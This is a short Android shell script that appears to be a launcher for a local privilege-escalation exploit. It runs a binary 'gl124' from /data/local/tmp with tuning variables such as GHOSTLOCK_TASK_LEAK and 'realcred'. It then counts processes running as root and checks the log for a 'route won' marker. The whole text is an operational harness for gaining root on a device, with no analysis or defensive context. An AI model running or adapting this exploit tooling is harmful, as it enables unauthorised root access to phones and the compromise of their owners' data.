#!/system/bin/sh
cd /data/local/tmp || exit 1
L=/data/local/tmp/gr_$$.log
(GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=2 GHOSTLOCK_W2_SECOND=realcred \
 GHOSTLOCK_FORCE_W1=1 GHOSTLOCK_FLUSH=1 GHOSTLOCK_CHILD_EXIT_SECS=60 \
 nohup ./gl124 >>"$L" 2>&1 </dev/null &)
sleep 60
echo "rootprocs=$(ps -A -o USER,NAME 2>/dev/null | grep -c '^root *gl')"
grep -acE 'route won' "$L"
